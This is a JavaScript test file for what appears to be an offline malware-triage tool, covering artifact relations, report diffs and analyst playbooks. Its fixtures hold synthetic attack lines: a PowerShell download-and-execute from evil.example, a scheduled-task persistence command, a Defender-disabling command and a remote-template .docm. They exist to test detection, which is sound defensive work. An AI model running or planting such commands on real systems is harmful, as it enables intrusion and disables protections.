// tests/re_3c.test.js
// Wave 3C: multi-sample board + heuristic relations, report revision diff,
// playbook library, and enriched read-only analyst prompt.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'quarscope-re-3c-'));
process.env.QUARSCOPE_DATA_DIR = dataDir;
const cases = require('../src/re_cases');
const boardMod = require('../src/re_board');

function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i];
    for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
  }
  return (c ^ 0xffffffff) >>> 0;
}
function makeZip(entries) {
  const locals = []; const centrals = []; let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(String(e.data || ''), 'utf8');
    const crc = crc32(data);
    const local = Buffer.alloc(30 + name.length);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4);
    local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26); name.copy(local, 30);
    locals.push(local, data);
    const central = Buffer.alloc(46 + name.length);
    central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(20, 4); central.writeUInt16LE(20, 6);
    central.writeUInt32LE(crc, 16); central.writeUInt32LE(data.length, 20); central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28); central.writeUInt32LE(offset, 42); name.copy(central, 46);
    centrals.push(central); offset += local.length + data.length;
  }
  const cd = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}
function fixtureCase(name, writer) {
  const dir = fs.mkdtempSync(path.join(dataDir, 'case-'));
  const created = cases.createCase({ name });
  assert.equal(created.ok, true);
  const id = created.case.id;
  writer(path.join(dir, '..'), id);
  return { id, dir: path.join(cases.casesRoot(), id) };
}

test('3C: case board detects heuristic relations with confidence and citations', () => {
  const fx = fixtureCase('Board case', (tmp, id) => {
    const ps1 = '$u = "http://evil.example/payload.exe"\nIEX (New-Object Net.WebClient).DownloadString($u)\nschtasks /create /tn Updater /tr payload.exe\n';
    fs.writeFileSync(path.join(tmp, 'dropper.ps1'), ps1);
    fs.writeFileSync(path.join(tmp, 'payload.exe'), Buffer.from('MZ synthetic payload placeholder'));
    fs.writeFileSync(path.join(tmp, 'bundle.zip'), makeZip([
      { name: 'payload.exe', data: 'MZ placeholder' },
      { name: 'dropper.ps1', data: ps1 },
    ]));
    assert.equal(cases.addArtifact(id, path.join(tmp, 'dropper.ps1')).ok, true);
    assert.equal(cases.addArtifact(id, path.join(tmp, 'payload.exe')).ok, true);
    assert.equal(cases.addArtifact(id, path.join(tmp, 'bundle.zip')).ok, true);
    // Second similar script shares URL and findings -> shared-infrastructure + same-family guess.
    fs.writeFileSync(path.join(tmp, 'dropper2.ps1'), ps1 + '\nWrite-Output "second stage"\n');
    assert.equal(cases.addArtifact(id, path.join(tmp, 'dropper2.ps1')).ok, true);
  });
  try {
    assert.equal(cases.triageCase(fx.id).ok, true);
    const built = cases.buildReport(fx.id);
    assert.equal(built.ok, true, JSON.stringify(built));
    const rels = built.report.relations;
    assert.ok(Array.isArray(rels) && rels.length >= 3, 'expected relations, got ' + JSON.stringify(rels));
    const types = new Set(rels.map((r) => r.type));
    for (const want of ['references', 'contains', 'shared-infrastructure', 'same-family-guess']) assert.ok(types.has(want), 'missing relation ' + want + ' in ' + [...types]);
    for (const rel of rels) {
      assert.equal(rel.hypothesis, true);
      assert.ok(['low', 'medium'].includes(rel.confidence), 'unexpected confidence ' + rel.confidence);
      assert.ok(rel.basis && rel.basis.length > 5);
      assert.ok(rel.citations.includes('[' + rel.source + ']') && rel.citations.includes('[' + rel.target + ']'));
    }
    assert.ok(rels.some((r) => r.type === 'references' && r.source === 'A1' && r.target === 'A2' && /filename/.test(r.basis)));
    assert.ok(rels.some((r) => r.type === 'contains' && r.source === 'A3' && r.target === 'A2'));
    assert.ok(rels.some((r) => r.type === 'shared-infrastructure' && r.source === 'A1' && r.target === 'A4'));
    assert.ok(rels.some((r) => r.type === 'same-family-guess' && r.source === 'A1' && r.target === 'A4'));
    assert.match(built.markdown, /## Artifact relations \(heuristic\)/);
    assert.match(built.markdown, /hypotheses for analyst follow-up/);
    assert.equal(built.markdown.includes(fx.dir), false);
    assert.equal(cases.verifyCase(fx.id).ok, true);

    const board = cases.board(fx.id);
    assert.equal(board.ok, true);
    assert.equal(board.totalArtifacts, 4);
    assert.equal(board.triaged, 4);
    assert.equal(board.artifacts.length, 4);
    assert.equal(board.artifacts[0].label, 'A1');
    assert.ok(board.artifacts[0].topFindings.length >= 1 && board.artifacts[0].topFindings[0].evidenceId);
    assert.ok(board.formats.PowerShell === 2);
    assert.ok(Array.isArray(board.relations) && board.relations.length === rels.length);
    assert.ok(Array.isArray(board.playbooks) && board.playbooks.find((p) => p.id === 'script').applicable === true);
    assert.ok(board.report && board.report.reportSha256);
  } finally { fs.rmSync(fx.dir, { recursive: true, force: true }); }
});

test('3C: report rebuild preserves previous snapshot and computes a material diff', () => {
  const fx = fixtureCase('Diff case', (tmp, id) => {
    fs.writeFileSync(path.join(tmp, 'first.ps1'), 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")\n');
    assert.equal(cases.addArtifact(id, path.join(tmp, 'first.ps1')).ok, true);
  });
  try {
    assert.equal(cases.triageCase(fx.id).ok, true);
    assert.equal(cases.buildReport(fx.id).ok, true);
    assert.equal(cases.reportDiff(fx.id).ok, false);
    assert.match(cases.reportDiff(fx.id).error, /no previous report/);

    const add = path.join(dataDir, 'second.ps1');
    fs.writeFileSync(add, 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")\nschtasks /create /tn Updater /tr x.ps1\nSet-MpPreference -DisableRealtimeMonitoring $true\n');
    assert.equal(cases.addArtifact(fx.id, add).ok, true);
    const manifest = cases.getCase(fx.id).case;
    assert.equal(manifest.report, null);
    assert.equal(manifest.reportStale, true);
    assert.ok(typeof manifest.previousReport.verdict === 'string' && manifest.previousReport.verdict.length > 0);
    assert.equal(fs.existsSync(path.join(fx.dir, 'report.prev.md')), true);
    assert.equal(fs.existsSync(path.join(fx.dir, 'report.prev.json')), true);

    assert.equal(cases.triageCase(fx.id).ok, true);
    const rebuilt = cases.buildReport(fx.id);
    assert.equal(rebuilt.ok, true, JSON.stringify(rebuilt));
    const diff = cases.reportDiff(fx.id);
    assert.equal(diff.ok, true);
    assert.equal(diff.changed, true);
    assert.ok(diff.artifacts.added.includes('A2'));
    assert.ok(diff.findings.added.some((f) => f.label === 'A2' && f.id === 'SCRIPT-PERSIST'));
    assert.ok(diff.findings.added.some((f) => f.label === 'A2' && f.id === 'SCRIPT-DEFENDER'));
    assert.ok(diff.summary.some((s) => /Artifact A2 added/.test(s)));
    assert.ok(diff.summary.some((s) => /New finding \[A2\]/.test(s)));
    assert.equal(JSON.stringify(diff).includes(dataDir), false);
    assert.equal(cases.verifyCase(fx.id).ok, true);

    // Rebuilding without changes captures the same findings as previous -> not material.
    assert.equal(cases.buildReport(fx.id).ok, true);
    const same = cases.reportDiff(fx.id);
    assert.equal(same.ok, true);
    assert.equal(same.changed, false);
    assert.match(same.summary[0], /No material changes/);
  } finally { fs.rmSync(fx.dir, { recursive: true, force: true }); }
});

test('3C: playbook library selects format playbooks and enriches the analyst prompt', () => {
  const fx = fixtureCase('Playbook case', (tmp, id) => {
    const docm = makeZip([
      { name: '[Content_Types].xml', data: '<Types/>' },
      { name: 'word/document.xml', data: '<w:document/>' },
      { name: 'word/vbaProject.bin', data: 'vba' },
      { name: 'word/_rels/settings.xml.rels', data: '<Relationships><Relationship Type="t" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>' },
    ]);
    fs.writeFileSync(path.join(tmp, 'invoice.docm'), docm);
    assert.equal(cases.addArtifact(id, path.join(tmp, 'invoice.docm')).ok, true);
  });
  try {
    assert.equal(cases.triageCase(fx.id).ok, true);
    assert.equal(cases.buildReport(fx.id).ok, true);
    const def = cases.playbook(fx.id);
    assert.equal(def.ok, true);
    assert.equal(def.playbook, 'static');
    assert.ok(def.steps.length >= 3);
    assert.equal(def.readOnly, true);
    assert.ok(def.playbooks.some((p) => p.id === 'office' && p.applicable === true && p.artifactCount === 1));
    assert.ok(def.playbooks.some((p) => p.id === 'apk' && p.applicable === false));

    const office = cases.playbook(fx.id, { playbook: 'office' });
    assert.equal(office.ok, true);
    assert.equal(office.playbook, 'office');
    assert.equal(office.steps.length, 4);
    assert.ok(office.steps.every((s) => Array.isArray(s.citations) && s.citations.includes('[A1]')));
    assert.match(office.steps[0].detail, /macro/i);
    assert.match(office.prompt, /Playbook: Office document \(office\)/);
    assert.match(office.prompt, /ev_\d{4}/);
    assert.match(office.prompt, /ATT&CK candidates \(static indicator mapping/);
    assert.match(office.prompt, /Cite artifacts as \[A1\] and evidence ledger ids/);
    assert.match(office.prompt, /offline: no network requests/);
    assert.equal(office.prompt.includes(fx.dir), false);

    const apk = cases.playbook(fx.id, { playbook: 'apk' });
    assert.equal(apk.ok, true);
    assert.match(apk.steps[0].title, /No matching artifacts/);
    const bad = cases.playbook(fx.id, { playbook: 'nope' });
    assert.equal(bad.ok, false);
    assert.match(bad.error, /unknown playbook/);
  } finally { fs.rmSync(fx.dir, { recursive: true, force: true }); }
});

test('3C: diffReports handles empty/identical/minimal reports safely', () => {
  const base = { verdict: { label: 'Low-risk static indicators', score: 10 }, artifacts: [], findings: [], attack: [], relations: [], disclosure: { externalTools: [] } };
  const none = boardMod.diffReports(base, JSON.parse(JSON.stringify(base)));
  assert.equal(none.ok, true);
  assert.equal(none.changed, false);
  assert.equal(boardMod.diffReports(null, base).ok, false);
  const next = JSON.parse(JSON.stringify(base));
  next.verdict = { label: 'High-risk static indicators', score: 70 };
  next.disclosure.externalTools = [{ analyzer: 'die' }];
  const d = boardMod.diffReports(base, next);
  assert.equal(d.changed, true);
  assert.match(d.summary[0], /Verdict changed/);
  assert.deepEqual(d.disclosure.externalToolsAdded, ['die']);
});
